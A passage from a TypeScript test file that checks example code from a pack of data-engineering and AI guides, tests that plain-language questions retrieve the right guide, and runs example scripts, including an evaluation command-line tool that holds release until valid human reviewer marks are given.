      'taken',
      'stopped',
    ]);
    expect([state(['a', ' ']), state(['a', ' ', 7])]).toEqual(['taken', 'stopped']);
    const due = '2026-01-01T00:00:00Z';
    const wait = (hours: number) =>
      receive({ rows: [], arrived: false, expected: due }, contract, Date.parse(due) + hours * 36e5).state;
    expect([wait(2), wait(2.01)]).toEqual(['waiting', 'stopped']);

    const { windows } = await code('data/streaming/windows-watermarks');
    const w = windows({ size: 10, wait: 5 });
    const event = (id: string, at: number) => ({ id, at, key: 'k', value: 1 });
    w.take(event('a', 1), 0);
    expect(w.take(event('other', 2), 0)).toEqual({ closed: [], late: null });
    expect(w.take(event('b', 14), 1).closed).toEqual([]);
    expect(w.take(event('c', 15), 2).closed).toEqual([{ from: 0, sums: { k: 1 } }]);
    expect(w.take(event('d', 9), 3).late).toMatchObject({ id: 'd' });
    expect(w.take(event('e', 10), 4).late).toBeNull();

    const { publishDay, openTable } = await code('data/storage-formats/partition-and-snapshot');
    const dir = tempDir();
    expect(publishDay(dir, 'a', [{ id: 1 }, { id: 2 }, { id: 3 }])).toBe(1);
    expect(publishDay(dir, 'b', [{ id: 4 }])).toBe(2);
    const find = (id: number) => openTable(dir).read({ id }).rows;
    expect([find(1), find(3), find(4), find(5)]).toEqual([[{ id: 1 }], [{ id: 3 }], [{ id: 4 }], []]);
    expect(openTable(dir).read().bytes).toBe('{"id":1}\n{"id":2}\n{"id":3}'.length + '{"id":4}'.length);

    const { tagOf } = await code('data/governance-privacy/tags-and-erasure');
    const lowered = (by: string, why: string) => tagOf({ a: { tag: 'secret', lowered: { to: 'open', by, why } } }, 'a');
    expect([lowered('Rae', 'a count'), lowered('Rae', ''), lowered('', 'a count')]).toEqual(['open', null, null]);
    expect([lowered('Rae', ' '), lowered(' ', 'a count')]).toEqual([null, null]);

    const metric = sql('data/analytics-metrics/metric-definition', [0, 1]);
    metric.db.exec("INSERT INTO visit VALUES ('a', 'a', '2026-01-01', 0), ('b', 'b', '2026-01-02', 0)");
    expect(metric.all(2, { from: '2026-01-01', to: '2026-01-02' })[0]!.visits).toBe(1);

    const { stuck } = await code('data/cost-operations/cost-and-freshness');
    const past = [{ started: 0, ended: 10 }];
    expect([stuck({ started: 0 }, past, 30), stuck({ started: 0 }, past, 31)]).toEqual([false, true]);

    const { review } = await code('custom/quality/unfinished-review');
    const speed = { what: 'loads fast', by: 'number', must: true, limit: 2.5, value: 2.5 };
    expect(review({ items: [speed], missing: [] }).verdict).toBe('go on');
  });
});

describe('finding the guides', () => {
  // Asked the way people ask, and not with the words of the guides.
  const asked: [string, string][] = [
    ['someone edited the system prompt and now replies are strange', 'ai/prompt-design'],
    ['model sometimes returns broken json', 'ai/structured-output-tools'],
    ['chatbot cannot find the paragraph that is clearly in our manual', 'ai/retrieval'],
    ['one tenant can see documents of another tenant in search', 'ai/retrieval/permission-aware-search'],
    ['is a three point gain in my eval real or noise', 'ai/evaluation/compare-two-versions'],
    ['can I trust a model to mark the answers of another model', 'ai/evaluation/grader-calibration'],
    ['the agent says it is finished but half of the checks never ran', 'ai/evaluation/incomplete-work'],
    ['agent keeps calling the same tool forever', 'ai/agents'],
    ['an email tricked the assistant into forwarding secrets', 'ai/safety-injection'],
    ['our token bill doubled last month', 'ai/cost-latency'],
    ['stop button in the chat does nothing', 'ai/conversation-ux'],
    ['what happens when the ai provider has an outage', 'ai/model-choice-fallback'],
    ['will this 8b model fit on a card with 8 gb', 'ai/local-inference'],
    ['customer names end up in our prompt logs', 'ai/privacy'],
    ['how do we notice that answers got worse in production', 'ai/monitoring'],
    ['ship the new model to a few users first', 'ai/monitoring/staged-rollout'],
    ['my classifier is suspiciously accurate', 'ai/machine-learning'],
    ['old sales change region when the customer moves', 'data/modelling/grain-and-history'],
    ['safely drop a column other teams read', 'data/modelling/schema-evolution'],
    ['rows deleted in the source stay in our copy', 'data/ingestion'],
    ['redo the last thirty days of a nightly job', 'data/orchestration'],
    ['a supplier sends files with empty values', 'data/quality'],
    ['kafka consumer restarts and counts events twice', 'data/streaming'],
    ['too many small parquet files', 'data/storage-formats'],
    ['sum is too high after joining two tables', 'data/sql-performance'],
    ['who is allowed to see salary columns', 'data/governance-privacy'],
    ['cannot rebuild the numbers of last year report', 'data/reproducibility'],
    ['two dashboards disagree on active users', 'data/analytics-metrics/metric-definition'],
    ['how many visitors do I need for an a/b test', 'data/analytics-metrics/experiment-size'],
    ['dashboard was stale for three days and nobody noticed', 'data/cost-operations'],
    ['judge a half finished prototype from a freelancer', 'custom/quality/unfinished-review'],
  ];

  it('gives the right guide for an everyday question, among all packs', () => {
    const folder = path.dirname(PACK);
    const files = readdirSync(folder).filter((f) => f.endsWith('.json'));
    const catalog = catalogFromPacks(
      Object.fromEntries(files.map((f) => [f, readFileSync(path.join(folder, f), 'utf8')])),
    );
    const knowledge = knowledgeFor({}, catalog);
    const place = asked.map(
      ([query, want]) => knowledge.search({ query }).hits.findIndex((h) => h.id.startsWith(want)) + 1,
    );
    const missed = asked.filter((_, i) => !place[i] || place[i]! > 3).map(([q]) => q);
    // Other packs come and go beside this one, so a few may slip.
    expect(missed.length, missed.join('; ')).toBeLessThanOrEqual(3);
    expect(place.filter((p) => p === 1).length).toBeGreaterThanOrEqual(25);
  });
});

describe('what the guides say about being tested', () => {
  it('is true: each guide that says so was run above', () => {
    const claim = entries.filter((e) => e.evidence === 'tested').map((e) => e.id);
    expect(claim.filter((id) => !used.has(id))).toEqual([]);
    expect(entries.filter((e) => !e.body.includes('tests/unit/data-ai-knowledge.test.ts')).map((e) => e.id)).toEqual(
      [],
    );
  });
});

const EXAMPLES = path.join(REPO, 'tests/qa/knowledge-data-ai');
describe.skipIf(!existsSync(EXAMPLES))('the larger examples built from the guides', () => {
  let run: Record<string, (dir: string) => Promise<Code>>;
  const load = async (name: string) =>
    ((await import(/* @vite-ignore */ pathToFileURL(path.join(EXAMPLES, name)).href)) as Code).run;
  beforeAll(async () => {
    run = {
      warehouse: await load('warehouse.mjs'),
      assistant: await load('assistant.mjs'),
      evaluation: await load('evaluation.mjs'),
    };
  });
  for (const name of ['warehouse', 'assistant', 'evaluation'])
    it(`${name}: every check holds, and twice the same`, async () => {
      const first = await run[name]!(tempDir());
      expect(first.checks.filter((c: Code) => !c.ok)).toEqual([]);
      expect(first.checks.length).toBeGreaterThanOrEqual(8);
      expect(await run[name]!(tempDir())).toEqual(first);
    });

  it('evaluation from the command line: valid marks go on to a person, one spoiled mark waits', () => {
    const dir = tempDir();
    const cli = (verb: string) =>
      execFileSync(process.execPath, [path.join(EXAMPLES, 'evaluation.mjs'), verb, dir], { encoding: 'utf8' });
    cli('queue');
    const queue = JSON.parse(readFileSync(path.join(dir, 'queue.json'), 'utf8')) as Code[];
    const marks = queue.map((q) => ({
      item: q.item,
      digest: q.digest,
      reviewer: 'Rae',
      reason: 'read it',
      decision: String(q.result).includes('or else') ? 'fail' : 'pass',
    }));
    const judge = (list: Code[]) => {
      writeFileSync(path.join(dir, 'decisions.json'), JSON.stringify(list));
      const got = JSON.parse(cli('judge')) as Code;
      return [got.release.go, got.people];
    };
    expect(judge(marks)).toEqual(['ask', queue.length]);
    for (const change of [
      { decision: 'pending' },
      { reviewer: '  ' },
      { reason: ' ' },
      { reviewer: ' writer new ' },
      { item: 'invoice-999' },
      { digest: 'x' },
    ])
      expect(judge([{ ...marks[0], ...change }, ...marks.slice(1)]), JSON.stringify(change)).toEqual([
        'wait',
        queue.length - 1,
      ]);
    expect(judge([...marks, { ...marks[0], decision: 'pending' }])).toEqual(['wait', queue.length - 1]);
    expect(judge([])).toEqual(['wait', 0]);
  }, 60_000);
});
